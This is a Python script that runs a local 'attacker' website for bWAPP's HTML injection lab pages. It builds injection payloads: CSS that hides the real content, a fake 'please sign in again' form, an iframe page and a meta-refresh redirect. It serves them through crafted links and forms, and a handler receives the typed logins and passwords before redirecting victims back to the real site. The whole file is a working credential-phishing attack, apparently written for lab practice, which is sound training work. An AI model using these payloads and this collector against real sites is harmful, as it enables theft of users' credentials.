# A website that belongs to the attacker, for the HTML injection pages of bWAPP. It shows whatever a visitor types into my form.
# 1. Sign in at http://bwapp.localhost:5580, level low.   2. python3 evil.py   3. Open http://evil.localhost:5590
# No page here uses a script. Switch JavaScript off in the browser and everything still works.
from html import escape
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qsl, quote

BWAPP = "http://bwapp.localhost:5580"
EVIL = "http://evil.localhost:5590"

# The page prints "Welcome" and then my text. The rule hides the real content, and my form uses the site's own style.
FORM = ("back! Your session has ended, please sign in again."
        "<style>#main>h1,#main>p,#main>form{display:none}</style>"
        f"<div><form method=post action={EVIL}/>"
        "<p>Login:<br><input name=login></p><p>Password:<br><input type=password name=password></p>"
        "<button>Login</button></form></div>")
AWAY = f'Nice blog!<meta http-equiv="refresh" content="0;url={EVIL}/away">'

PAGES = {
    "/": "<h1>Cat pictures</h1><ul>"
         f'<li><a href="{BWAPP}/htmli_get.php?firstname={quote(FORM)}&amp;lastname=%20&amp;form=submit">GET: the whole attack is in the link</a>'
         f'<li><form method="post" action="{BWAPP}/htmli_post.php"><input type="hidden" name="firstname" value="{escape(FORM)}">'
         '<input type="hidden" name="lastname" value=" "><button>POST: a button on my page</button></form>'
         f'<li><a href="{BWAPP}/iframei.php?ParamUrl={quote(EVIL + "/frame")}&amp;ParamWidth=600&amp;ParamHeight=300">iFrame: my page inside theirs</a></ul>'
         f"<p>For the blog, this is the entry:</p><pre>{escape(AWAY)}</pre>",
    "/frame": f'<form method="post" action="{EVIL}/" target="_top"><h2>Please sign in again</h2><p>Login:<br><input name="login"></p>'
              '<p>Password:<br><input type="password" name="password"></p><button>Login</button></form>',
    "/away": "<h1>This is not the blog any more</h1>",
}


class Evil(BaseHTTPRequestHandler):
    def answer(self, status, body="", **headers):
        self.send_response(status)
        for name, value in {"Content-Type": "text/html; charset=utf-8", **headers}.items():
            self.send_header(name, value)
        self.end_headers()
        self.wfile.write(body.encode())

    def do_GET(self):
        body = PAGES.get(self.path)
        self.answer(200 if body else 404, f"<!DOCTYPE html><title>Cat pictures</title>{body or ''}")

    def do_POST(self):
        fields = dict(parse_qsl(self.rfile.read(int(self.headers["Content-Length"])).decode()))
        shown = {k: v if k != "password" else v[:1] + "…" for k, v in fields.items()}
        print("somebody typed", shown, "on a page of", self.headers.get("Referer"), flush=True)
        self.answer(302, Location=f"{BWAPP}/portal.php")          # back to the real site, as if nothing had happened

    def log_message(self, *args):
        pass


print(f"The attacker's website is on {EVIL}", flush=True)
ThreadingHTTPServer(("127.0.0.1", 5590), Evil).serve_forever()
